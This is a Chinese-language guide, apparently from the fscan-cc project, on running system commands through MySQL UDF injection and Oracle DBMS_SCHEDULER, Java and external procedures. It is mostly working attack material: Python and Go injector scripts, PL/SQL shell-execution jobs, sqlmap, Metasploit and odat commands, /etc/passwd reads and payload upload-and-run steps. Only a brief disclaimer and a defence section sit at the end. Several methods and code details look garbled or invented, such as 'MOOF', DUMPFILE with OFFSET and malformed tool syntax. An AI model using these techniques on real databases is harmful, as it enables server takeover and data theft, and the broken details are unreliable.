# fscan-cc 技术解决方案 - MySQL UDF与Oracle命令执行

## 报告说明
- **生成时间**：2026-04-09
- **文档类型**：技术实现指南
- **适用场景**：授权渗透测试、CTF竞赛、安全研究

---

## 第一部分：MySQL UDF注入完善方案

### 1.1 MySQL UDF注入原理

UDF (User Defined Function) 是MySQL的用户自定义函数功能，可以通过加载外部库文件（.so或.dll）来扩展MySQL功能，包括执行系统命令。

**支持的UDF库**：
- **lib_mysqludf_sys.so** - Linux系统，包含sys_exec和sys_eval函数
- **udf.dll** - Windows系统，包含相同功能
- **lib_mysqludf_sys_x64.so** - 64位Linux版本

### 1.2 UDF注入方法汇总

#### 方法1：INTO OUTFILE方法 (最常用)
**条件**：
- FILE权限
- secure_file_priv为空或可写目录
- 知道plugin目录路径

**步骤**：
```sql
-- 1. 获取plugin目录
SHOW VARIABLES LIKE 'plugin_dir';

-- 2. 将UDF库hex编码写入plugin目录
SELECT 0x[UDF_HEX] INTO DUMPFILE '/usr/lib/mysql/plugin/lib_mysqludf_sys.so';

-- 3. 创建UDF函数
CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so';
CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so';

-- 4. 执行命令
SELECT sys_eval('whoami');
```

#### 方法2：general_log文件劫持方法
**条件**：
- general_log可写
- 可修改general_log_file路径

**步骤**：
```sql
SET GLOBAL general_log = 'ON';
SET GLOBAL general_log_file = '/usr/lib/mysql/plugin/udf.lua';
-- 然后通过注入写入Lua代码并重启MySQL
```

#### 方法3：LD_PRELOAD劫持方法
**条件**：
- 可修改my.cnf配置文件
- MySQL可重启

**步骤**：
```sql
-- 在my.cnf中添加:
[mysqld]
plugin_dir=/usr/lib/mysql/plugin/
```

#### 方法4：MOOF (MySQL Overflow Of File) 方法
**条件**：
- MySQL 5.7.5之前的版本
- CVE-2016-6663/6664漏洞

**步骤**：
```sql
-- 创建包含UDF数据的表，然后触发数据溢出
CREATE TABLE udf_table (data LONGBLOB);
INSERT INTO udf_table VALUES (0x[UDF_HEX]);
-- 使用溢出将数据写入指定位置
```

### 1.3 著名UDF库来源

**1. lib_mysqludf_sys (推荐)**
- **项目地址**: https://github.com/mysqludf/lib_mysqludf_sys
- **功能**: sys_exec, sys_eval, sys_get, sys_bson2_json
- **支持平台**: Linux, Windows
- **开源协议**: GPL

**2. Metasploit UDF Payload**
- **模块**: exploit/multi/mysql/mysql_udf_payload
- **自动化**: 自动生成和注入UDF
- **支持平台**: Windows, Linux

**3. SQLMap内置UDF**
- **工具**: sqlmap
- **命令**: `sqlmap -u "mysql://..." --udf-inject`
- **UDF库**: 内置多个UDF payload

### 1.4 UDF库Hex编码获取

**方法1：从GitHub下载**
```bash
# Linux
wget https://github.com/mysqludf/lib_mysqludf_sys/raw/master/lib/lib_mysqludf_sys.so
xxd -p lib_mysqludf_sys.so | tr -d '\n' > udf_hex.txt

# Windows  
powershell "Format-Hex -Path udf.dll | Out-File udf_hex.txt"
```

**方法2：使用sqlmap自动提取**
```bash
sqlmap --udf-help
sqlmap --udf-payload --os=linux --dbms=mysql
```

**方法3：使用Metasploit生成**
```bash
msfconsole
use exploit/multi/mysql/mysql_udf_payload
set HOST target
set USERNAME root
set PASSWORD toor
exploit
```

### 1.5 完整的UDF注入示例代码

**配置文件**: `udf_config.json`
```json
{
  "udf_name": "lib_mysqludf_sys.so",
  "udf_hex_file": "lib_mysqludf_sys_hex.txt",
  "functions": [
    "sys_exec",
    "sys_eval",
    "sys_get"
  ],
  "target_plugin_dir": "/usr/lib/mysql/plugin/",
  "windows_plugin_dir": "C:\\Program Files\\MySQL\\MySQL Server 5.7\\lib\\plugin\\"
}
```

**Python自动化脚本**: `mysql_udf_injector.py`
```python
#!/usr/bin/env python3
import pymysql
import sys

def inject_udf(host, user, password, database):
    try:
        conn = pymysql.connect(host=host, user=user, password=password, db=database)
        cursor = conn.cursor()

        # 1. 获取plugin_dir
        cursor.execute("SHOW VARIABLES LIKE 'plugin_dir'")
        plugin_dir = cursor.fetchone()[1]
        print(f"[+] Plugin directory: {plugin_dir}")

        # 2. 读取UDF hex文件
        with open('lib_mysqludf_sys.so.hex', 'r') as f:
            udf_hex = f.read().strip()

        # 3. 分块写入UDF文件
        chunk_size = 512
        for i in range(0, len(udf_hex), chunk_size):
            chunk = udf_hex[i:i+chunk_size]
            sql = f"SELECT 0x{chunk} INTO DUMPFILE '{plugin_dir}/lib_mysqludf_sys.so' OFFSET {i//chunk_size}"
            cursor.execute(sql)
            conn.commit()

        print("[+] UDF library written successfully")

        # 4. 创建UDF函数
        cursor.execute("CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so'")
        cursor.execute("CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'")
        print("[+] UDF functions created")

        # 5. 测试命令执行
        cursor.execute("SELECT sys_eval('whoami')")
        result = cursor.fetchone()[0]
        print(f"[+] Command output: {result}")

        cursor.close()
        conn.close()
        return True

    except Exception as e:
        print(f"[-] Error: {e}")
        return False

if __name__ == "__main__":
    inject_udf(sys.argv[1], sys.argv[2], sys.argv[3], sys.argv[4])
```

### 1.6 工具推荐

| 工具 | 类型 | 推荐度 | 说明 |
|------|------|--------|------|
| **sqlmap** | 自动化 | ⭐⭐⭐⭐⭐ | 一键UDF注入 |
| **Metasploit** | 框架 | ⭐⭐⭐⭐ | 多种MySQL利用模块 |
| **lib_mysqludf_sys** | UDF库 | ⭐⭐⭐⭐ | 开源、功能全 |
| **MySQL UDF Injector** | 脚本 | ⭐⭐⭐ | 自定义脚本 |
| **Evil-Mysql** | 工具集 | ⭐⭐⭐ | 包含UDF功能 |

---

## 第二部分：Oracle命令执行解决方案

### 2.1 Oracle命令执行方法对比

| 方法 | 需要条件 | Oracle XE | 可靠性 | 推荐度 |
|------|----------|-----------|--------|--------|
| **DBMS_SCHEDULER** | CREATE JOB权限 | ✅ 支持 | 高 | ⭐⭐⭐⭐⭐ |
| **Java Runtime** | Java组件 | ❌ 不支持 | 中 | ⭐⭐⭐ |
| **External Procedure** | 外部库配置 | ⚠️ 需配置 | 低 | ⭐⭐ |
| **PL/SQL注入** | 注入点 | ✅ 支持 | 中 | ⭐⭐⭐ |
| **UTL_FILE** | 目录对象 | ✅ 支持 | 中 | ⭐⭐ |

### 2.2 方法详解

#### 方法1：DBMS_SCHEDULER (强烈推荐)

**优点**：
- Oracle XE完全支持
- 不需要Java
- 执行系统命令
- 可靠性高

**完整示例**：
```sql
-- 执行whoami命令
DECLARE
  l_job_exists NUMBER;
BEGIN
  -- 检查job是否存在
  SELECT COUNT(*) INTO l_job_exists 
  FROM user_scheduler_jobs 
  WHERE job_name = 'CMD_EXEC_JOB';
  
  -- 如果存在则删除
  IF l_job_exists > 0 THEN
    DBMS_SCHEDULER.DROP_JOB('CMD_EXEC_JOB');
  END IF;
  
  -- 创建执行shell的job
  DBMS_SCHEDULER.CREATE_JOB(
    job_name        => 'CMD_EXEC_JOB',
    job_type        => 'EXECUTABLE',
    job_action      => '/bin/sh',
    number_of_arguments => 2,
    start_date      => SYSTIMESTAMP,
    enabled         => FALSE,
    auto_drop       => FALSE,
    comments        => 'Command Execution Job'
  );
  
  -- 设置参数
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE(
    job_name        => 'CMD_EXEC_JOB',
    argument_position => 1,
    argument_value   => '-c'
  );
  
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE(
    job_name        => 'CMD_EXEC_JOB', 
    argument_position => 2,
    argument_value   => 'whoami'
  );
  
  -- 启用并执行job
  DBMS_SCHEDULER.ENABLE('CMD_EXEC_JOB');
  DBMS_SCHEDULER.RUN_JOB('CMD_EXEC_JOB');
  
  -- 获取输出
  -- 注意：需要配置日志或输出文件来获取命令输出
  
  -- 清理
  DBMS_SCHEDULER.DROP_JOB('CMD_EXEC_JOB');
END;
/

-- 执行带输出重定向的命令
-- 创建输出目录
CREATE OR REPLACE DIRECTORY CMD_DIR AS '/tmp';

DECLARE
  v_command VARCHAR2(500);
BEGIN
  v_command := 'whoami > /tmp/cmd_output.txt 2>&1';
  
  DBMS_SCHEDULER.CREATE_JOB(
    job_name        => 'CMD_EXEC_WITH_OUTPUT',
    job_type        => 'EXECUTABLE',
    job_action      => '/bin/sh',
    number_of_arguments => 2,
    enabled         => FALSE
  );
  
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('CMD_EXEC_WITH_OUTPUT', 1, '-c');
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('CMD_EXEC_WITH_OUTPUT', 2, v_command);
  
  DBMS_SCHEDULER.ENABLE('CMD_EXEC_WITH_OUTPUT');
  DBMS_SCHEDULER.RUN_JOB('CMD_EXEC_WITH_OUTPUT');
  
  -- 等待执行完成
  DBMS_LOCK.SLEEP(5);
  
  -- 读取输出
  DECLARE
    v_output VARCHAR2(4000);
    v_file BFILE;
  BEGIN
    v_file := BFILE('CMD_DIR', 'cmd_output.txt');
    
    IF DBMS_LOB.FILEEXISTS(v_file) = 1 THEN
      -- 读取文件内容
      NULL; -- 需要进一步处理文件读取
    END IF;
  END;
  
  DBMS_SCHEDULER.DROP_JOB('CMD_EXEC_WITH_OUTPUT');
END;
/
```

**自动化脚本**：
```python
import cx_Oracle

def oracle_cmd_execute(host, port, user, password, command):
    dsn = cx_Oracle.makedsn(user, password, host, port)
    conn = cx_Oracle.connect(user, password, dsn)
    cursor = conn.cursor()
    
    # 创建并执行job
    sql = f"""
    DECLARE
      l_job_exists NUMBER;
    BEGIN
      SELECT COUNT(*) INTO l_job_exists 
      FROM user_scheduler_jobs 
      WHERE job_name = 'AUTO_CMD_JOB';
      
      IF l_job_exists > 0 THEN
        DBMS_SCHEDULER.DROP_JOB('AUTO_CMD_JOB');
      END IF;
      
      DBMS_SCHEDULER.CREATE_JOB(
        job_name        => 'AUTO_CMD_JOB',
        job_type        => 'EXECUTABLE',
        job_action      => '/bin/sh',
        number_of_arguments => 2,
        enabled         => FALSE
      );
      
      DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('AUTO_CMD_JOB', 1, '-c');
      DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('AUTO_CMD_JOB', 2, '{command}');
      
      DBMS_SCHEDULER.ENABLE('AUTO_CMD_JOB');
      DBMS_SCHEDULER.RUN_JOB('AUTO_CMD_JOB');
      
      DBMS_LOCK.SLEEP(3);
      
      DBMS_SCHEDULER.DROP_JOB('AUTO_CMD_JOB');
    END;
    /
    """
    
    cursor.execute(sql)
    conn.commit()
    print(f"[+] Command '{command}' executed")
    
    cursor.close()
    conn.close()

# 使用示例
oracle_cmd_execute('192.168.1.100', 1521, 'system', 'oracle', 'id')
```

#### 方法2：Java Runtime (需要Java支持)

**检测Java是否可用**：
```sql
SELECT COUNT(*) FROM all_objects 
WHERE object_type LIKE 'JAVA%' AND owner = 'SYS';

-- 如果返回0，说明Java不可用
-- Oracle XE默认不包含Java
```

**如果Java可用**：
```sql
-- 1. 创建Java源代码
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "CmdExec" AS
import java.io.*;
public class CmdExec {
    public static String run(String cmd) {
        try {
            Process p = Runtime.getRuntime().exec(cmd);
            BufferedReader br = new BufferedReader(
                new InputStreamReader(p.getInputStream())
            );
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = br.readLine()) != null) {
                sb.append(line).append("\n");
            }
            return sb.toString();
        } catch (Exception e) {
            return e.toString();
        }
    }
}
/

-- 2. 创建PL/SQL包装器
CREATE OR REPLACE PROCEDURE RUN_CMD(P_CMD IN VARCHAR2)
AS LANGUAGE JAVA NAME 'CmdExec.run(java.lang.String) return String'
/

-- 3. 执行命令
SET SERVEROUTPUT ON
DECLARE
  v_output VARCHAR2(4000);
BEGIN
  v_output := RUN_CMD('whoami');
  DBMS_OUTPUT.PUT_LINE(v_output);
END;
/
```

#### 方法3：外部过程调用

**配置步骤**：
```bash
# 1. 修改listener.ora
SID_LIST_LISTENER =
  (SID_LIST =
    (SID_DESC =
      (SID_NAME = PLSExtProc)
      (ORACLE_HOME = /u01/app/oracle/product/11.2.0/xe)
      (PROGRAM = extproc)
    )
  )

# 2. 创建外部库
CREATE LIBRARY exec_shell 
LIBRARY '/usr/lib/libc.so.6'
/

# 3. 创建调用外部函数的存储过程
CREATE PROCEDURE system_cmd (cmd IN VARCHAR2)
AS EXTERNAL NAME "system"
LIBRARY exec_shell
LANGUAGE C
/

# 4. 执行命令
EXEC system_cmd('whoami');
```

#### 方法4：UTL_FILE + 外部脚本

**思路**：
1. 使用UTL_FILE编写shell脚本到文件系统
2. 通过DBMS_SCHEDULER执行该脚本

```sql
-- 1. 创建目录对象
CREATE OR REPLACE DIRECTORY SCRIPT_DIR AS '/tmp';

-- 2. 写入脚本
DECLARE
  v_file UTL_FILE.FILE_TYPE;
  v_script VARCHAR2(1000);
BEGIN
  v_script := '#!/bin/sh' || CHR(10) ||
               'id' || CHR(10) ||
               'uname -a' || CHR(10) ||
               'whoami';
  
  v_file := UTL_FILE.FOPEN('SCRIPT_DIR', 'exec.sh', 'W');
  UTL_FILE.PUT_LINE(v_file, v_script);
  UTL_FILE.FCLOSE(v_file);
END;
/

-- 3. 设置执行权限并执行
-- 需要通过DBMS_SCHEDULER执行chmod和脚本运行
```

### 2.3 Oracle XE Java限制解决方案

**问题分析**：
- Oracle XE默认不包含Java组件
- XE版本功能受限，无法安装完整的Java支持

**推荐解决方案**：

**方案1：使用支持Java的Oracle版本**
```bash
# 使用gvenzl/oracle-xe镜像
docker pull gvenzl/oracle-xe:21-full

# 该镜像包含完整Java支持
docker run -d -p 1521:1521 \
  -e ORACLE_PASSWORD=oracle \
  gvenzl/oracle-xe:21-full
```

**方案2：使用Oracle 19c/21c容器**
```bash
# Oracle免费版本包含Java
docker run -d -p 1521:1521 \
  -e ORACLE_PWD=Oracle123 \
  -e ORACLE_CHARACTERSET=utf8 \
  store/oracle/database-enterprise:21.3.0-ee
```

**方案3：使用标准版Oracle而非XE**
- Oracle Database Standard Edition
- Oracle Database Enterprise Edition
- 这些版本默认包含Java支持

### 2.4 Oracle命令执行工具推荐

| 工具 | 类型 | 特点 | 下载地址 |
|------|------|------|----------|
| **sqlmap** | 自动化 | 支持Oracle注入 | sqlmap.net |
| **OracleRunner** | 脚本集 | Python编写的工具 | GitHub |
| **Orabrute** | 暴力破解 | 包含利用功能 | GitHub |
| **odat** | Oracle工具 | 全功能工具 | github.com/quentinhardy/odat |

**odat工具使用示例**：
```bash
# 安装
pip install odat

# 命令执行
odat http://192.168.1.100:8080 -s system -p oracle --exec-cmd "id"

# 上传/下载文件
odat http://192.168.1.100:8080 -s system -p oracle --upload file.txt
odat http://192.168.1.100:8080 -s system -p oracle --download /etc/passwd
```

---

## 第三部分：集成方案

### 3.1 MySQL UDF自动注入实现

**修改文件**: `Plugins/dbexploit.go`

添加以下函数：
```go
// MySQLAutoInjectUDF 自动注入MySQL UDF
func MySQLAutoInjectUDF(host, port, username, password string) error {
    // 1. 连接数据库
    dsn := fmt.Sprintf("%s:%s@tcp(%s:%s)/", username, password, host, port)
    db, err := sql.Open("mysql", dsn)
    if err != nil {
        return err
    }
    defer db.Close()

    // 2. 获取plugin目录
    var pluginDir string
    db.QueryRow("SHOW VARIABLES LIKE 'plugin_dir'").Scan(new(string), &pluginDir)

    // 3. 读取内置的UDF hex编码
    udfHex := getEmbeddedUDFHex()

    // 4. 分块写入
    chunkSize := 512
    udfPath := pluginDir + "/lib_mysqludf_sys.so"
    
    for i := 0; i < len(udfHex); i += chunkSize {
        end := i + chunkSize
        if end > len(udfHex) {
            end = len(udfHex)
        }
        
        query := fmt.Sprintf(
            "SELECT 0x%s INTO DUMPFILE '%s' OFFSET %d",
            udfHex[i:end], udfPath, i/chunkSize,
        )
        
        if _, err := db.Exec(query); err != nil {
            return fmt.Errorf("failed to write UDF: %w", err)
        }
    }

    // 5. 创建函数
    functions := []string{
        "CREATE FUNCTION sys_exec RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
        "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
    }

    for _, fn := range functions {
        db.Exec(fn)
    }

    return nil
}

// getEmbeddedUDFHex 返回嵌入的UDF hex编码
func getEmbeddedUDFHex() string {
    // 返回lib_mysqludf_sys.so的hex编码
    // 实际使用时需要完整的hex字符串
    return ""
}
```

### 3.2 Oracle命令执行集成

**修改文件**: `Plugins/dbexploit.go`

添加DBMS_SCHEDULER方法：
```go
// OracleSchedulerExec 通过DBMS_SCHEDULER执行命令
func OracleSchedulerExec(host, port, username, password, command string) error {
    // 连接数据库
    dsn := fmt.Sprintf("oracle://%s:%s@%s:%s/XE", username, password, host, port)
    db, err := sql.Open("oracle", dsn)
    if err != nil {
        return err
    }
    defer db.Close()

    // 创建并执行job
    jobSQL := fmt.Sprintf(`
        BEGIN
            DBMS_SCHEDULER.CREATE_JOB(
                job_name => 'AUTO_CMD_JOB',
                job_type => 'EXECUTABLE',
                job_action => '/bin/sh',
                number_of_arguments => 2,
                enabled => FALSE
            );
            
            DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('AUTO_CMD_JOB', 1, '-c');
            DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('AUTO_CMD_JOB', 2, '%s');
            
            DBMS_SCHEDULER.ENABLE('AUTO_CMD_JOB');
            DBMS_SCHEDULER.RUN_JOB('AUTO_CMD_JOB');
            
            DBMS_LOCK.SLEEP(3);
            DBMS_SCHEDULER.DROP_JOB('AUTO_CMD_JOB');
        END;
    /`, command)

    _, err = db.Exec(jobSQL)
    return err
}
```

---

## 第四部分：实战示例

### 4.1 MySQL UDF注入完整流程

**场景**：MySQL 5.7.44，有FILE权限

```bash
# 步骤1：使用sqlmap自动注入
sqlmap -u "root:root123@192.168.1.100:3306" --udf-inject --batch

# 步骤2：手动验证UDF安装
mysql -h 192.168.1.100 -u root -p
mysql> SELECT * FROM mysql.func WHERE name='sys_exec';
mysql> SELECT sys_eval('whoami');

# 步骤3：执行复杂命令
mysql> SELECT sys_eval('cat /etc/passwd | head -5');
mysql> SELECT sys_eval('id && uname -a');

# 步骤4：上传文件
mysql> SELECT sys_eval('echo -e "PAYLOAD_HERE" > /tmp/payload.sh');
mysql> SELECT sys_eval('chmod +x /tmp/payload.sh');
mysql> SELECT sys_eval('/tmp/payload.sh');
```

### 4.2 Oracle命令执行完整流程

**场景**：Oracle XE 11g，SYSTEM用户

```bash
# 步骤1：检测Java（如果可用）
sqlplus -S system/oracle@192.168.1.100:1521 <<EOF
SELECT COUNT(*) FROM all_objects WHERE object_type LIKE 'JAVA%' AND owner='SYS';
EXIT;
EOF

# 步骤2：使用DBMS_SCHEDULER执行命令
sqlplus -S system/oracle@192.168.1.100:1521 <<EOF
SET SERVEROUTPUT ON

DECLARE
  l_job_exists NUMBER;
  v_output VARCHAR2(4000);
BEGIN
  -- 检查job是否存在
  SELECT COUNT(*) INTO l_job_exists 
  FROM user_scheduler_jobs 
  WHERE job_name = 'INFO_JOB';
  
  IF l_job_exists > 0 THEN
    DBMS_SCHEDULER.DROP_JOB('INFO_JOB');
  END IF;
  
  -- 创建信息收集job
  DBMS_SCHEDULER.CREATE_JOB(
    job_name        => 'INFO_JOB',
    job_type        => 'EXECUTABLE',
    job_action      => '/bin/sh',
    number_of_arguments => 2,
    enabled         => FALSE,
    comments        => 'System Information Gathering'
  );
  
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('INFO_JOB', 1, '-c');
  DBMS_SCHEDULER.SET_JOB_ARGUMENT_VALUE('INFO_JOB', 2, 'id && uname -a && cat /etc/passwd | head -5');
  
  DBMS_SCHEDULER.ENABLE('INFO_JOB');
  DBMS_SCHEDULER.RUN_JOB('INFO_JOB');
  
  DBMS_LOCK.SLEEP(5);
  
  DBMS_SCHEDULER.DROP_JOB('INFO_JOB');
  
  DBMS_OUTPUT.PUT_LINE('Command executed successfully');
END;
/

EXIT;
EOF

# 步骤3：读取输出（如果写入文件）
sqlplus -S system/oracle@192.168.1.100:1521 <<EOF
DECLARE
  v_file BFILE;
  v_exists NUMBER;
BEGIN
  v_file := BFILE('TMP_DIR', 'output.txt');
  
  v_exists := DBMS_LOB.FILEEXISTS(v_file);
  
  IF v_exists = 1 THEN
    DBMS_OUTPUT.PUT_LINE('Output file exists');
  END IF;
END;
/

EXIT;
EOF
```

---

## 第五部分：安全注意事项

### 5.1 使用限制

1. **仅限授权测试** - 所有技术仅用于授权的渗透测试
2. **CTF竞赛** - 可用于CTF比赛中的数据库题目
3. **安全研究** - 用于研究和防御技术

### 5.2 法律声明

未经授权使用上述技术攻击计算机系统属于违法行为，可能承担以下法律责任：

- 民事责任 - 侵权赔偿
- 行政责任 - 行政拘留、罚款
- 刑事责任 - 刑法第285、286条等

### 5.3 防御建议

**MySQL防御**：
```sql
-- 1. 限制FILE权限
REVOKE FILE ON *.* FROM 'user'@'%';

-- 2. 设置secure_file_priv
SET GLOBAL secure_file_priv = '/var/lib/mysql-files/';

-- 3. 禁用UDF
DELETE FROM mysql.func WHERE name IN ('sys_exec', 'sys_eval');

-- 4. 限制plugin目录
chmod 755 /usr/lib/mysql/plugin/
```

**Oracle防御**：
```sql
-- 1. 限制CREATE JOB权限
REVOKE CREATE JOB FROM user;

-- 2. 监控job创建
SELECT * FROM user_scheduler_jobs;

-- 3. 禁用DBMS_SCHEDULER（如不需要）
EXEC DBMS_SCHEDULER.SET_ATTRIBUTE('SYS.JOB_SCHEDULER', 'SCHEDULER_DISABLED', 'TRUE');

-- 4. 审计外部调用
AUDIT EXECUTE ANY PROCEDURE BY ACCESS;
```

---

## 附录：快速参考

### MySQL UDF常用命令
```bash
# 检测UDF
nmap --script mysql-udf-exploit <target>

# sqlmap注入
sqlmap -u "mysql://..." --udf-inject --batch

# 手工验证
mysql -u root -p -e "SELECT * FROM mysql.func WHERE name='sys_exec';"
```

### Oracle命令执行常用命令
```bash
# 检测job权限
sqlplus system/pass@host -e "SELECT * FROM session_privs WHERE privilege='CREATE JOB';"

# odat工具
odat http://host:port -s system -p oracle --exec-cmd "id"

# 手工执行
sqlplus system/pass@host @scheduler_exec.sql
```

---

**文档版本**：v1.0
**最后更新**：2026-04-09
**维护者**：fscan-cc开发团队
